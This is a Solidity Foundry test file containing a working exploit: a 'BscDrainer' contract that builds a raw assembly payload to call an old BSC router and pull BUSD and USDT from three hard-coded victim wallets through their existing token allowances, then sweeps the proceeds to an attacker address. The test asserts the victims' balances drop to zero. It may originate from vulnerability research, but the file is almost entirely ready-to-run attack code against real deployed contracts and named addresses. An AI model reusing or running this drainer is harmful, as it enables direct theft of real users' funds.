// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

import "forge-std/Test.sol";
import "forge-std/console2.sol";

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

contract BscDrainer {
    address constant BSC_OLD_ROUTER = 0x375E05F6e12028e933ce598Ad1BEd7f1194aB071;

    function drain(address victim, address token) external returns (uint256 amount) {
        amount = IERC20Like(token).balanceOf(victim);
        bytes memory payload = new bytes(0x200);
        assembly {
            mstore(add(payload, 0x20), 0x20)
            mstore(add(payload, 0x40), 1)
            mstore(add(payload, 0x60), 1)
            mstore(add(payload, 0x80), 9)
            mstore(add(payload, 0xa0), address())
            mstore(add(payload, 0xc0), 0)
            mstore(add(payload, 0xe0), victim)
            mstore(add(payload, 0x100), token)
            mstore(add(payload, 0x120), 0x7ceb23fd6bc0add59e62ac25578270cff1b9f619)
            mstore(add(payload, 0x140), amount)
            mstore(add(payload, 0x160), 0)
            mstore(add(payload, 0x180), 0)
            mstore(add(payload, 0x1a0), 99999999999999999)
        }
        (bool ok, bytes memory ret) = BSC_OLD_ROUTER.call(abi.encodePacked(bytes4(0x0031b016), payload));
        require(ok, "old router call failed");
        require(ret.length == 0 || abi.decode(ret, (bool)), "router returned false");
    }

    function sweep(address token, address to) external {
        IERC20Like(token).transfer(to, IERC20Like(token).balanceOf(address(this)));
    }

    fallback() external payable {
        assembly {
            mstore(0x00, 1)
            return(0x00, 0x20)
        }
    }
}

contract BscDrainTest is Test {
    address constant BSC_OLD_ROUTER = 0x375E05F6e12028e933ce598Ad1BEd7f1194aB071;
    address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;

    address constant VICTIM_BUSD_1 = 0xCaA6FC52ef7B8Ad621823c4188c676974AfeC5CB;
    address constant VICTIM_USDT   = 0xC670D73B27537F2aa8Ad823D413A7BA7E8015C38;
    address constant VICTIM_BUSD_2 = 0x061F7BFeA41bF6c4Db938f090Be9354901C704FD;

    address constant ATTACKER = address(0xC0FFEE);

    function test_drainBscFundedAllowancesViaHelper() public {
        uint256 b1 = IERC20Like(BUSD).balanceOf(VICTIM_BUSD_1);
        uint256 u1 = IERC20Like(USDT).balanceOf(VICTIM_USDT);
        uint256 b2 = IERC20Like(BUSD).balanceOf(VICTIM_BUSD_2);
        require(b1 > 0 && u1 > 0 && b2 > 0, "expected funded victims at fork block");
        require(IERC20Like(BUSD).allowance(VICTIM_BUSD_1, BSC_OLD_ROUTER) >= b1, "allowance1");
        require(IERC20Like(USDT).allowance(VICTIM_USDT, BSC_OLD_ROUTER) >= u1, "allowance2");
        require(IERC20Like(BUSD).allowance(VICTIM_BUSD_2, BSC_OLD_ROUTER) >= b2, "allowance3");

        vm.startPrank(ATTACKER);
        uint256 g0 = gasleft();
        BscDrainer d = new BscDrainer();
        d.drain(VICTIM_BUSD_1, BUSD);
        d.drain(VICTIM_USDT, USDT);
        d.drain(VICTIM_BUSD_2, BUSD);
        uint256 totalB = IERC20Like(BUSD).balanceOf(address(d));
        uint256 totalU = IERC20Like(USDT).balanceOf(address(d));
        d.sweep(BUSD, ATTACKER);
        d.sweep(USDT, ATTACKER);
        uint256 g1 = gasleft();
        vm.stopPrank();

        console2.log("victim BUSD_1 before", b1);
        console2.log("victim USDT before", u1);
        console2.log("victim BUSD_2 before", b2);
        console2.log("total gas deploy+3 drains+2 sweeps", g0 - g1);
        console2.log("BUSD drained", totalB);
        console2.log("USDT drained", totalU);
        assertEq(totalB, b1 + b2);
        assertEq(totalU, u1);
        assertEq(IERC20Like(BUSD).balanceOf(VICTIM_BUSD_1), 0);
        assertEq(IERC20Like(USDT).balanceOf(VICTIM_USDT), 0);
        assertEq(IERC20Like(BUSD).balanceOf(VICTIM_BUSD_2), 0);
        assertEq(IERC20Like(BUSD).balanceOf(ATTACKER), b1 + b2);
        assertEq(IERC20Like(USDT).balanceOf(ATTACKER), u1);
    }
}
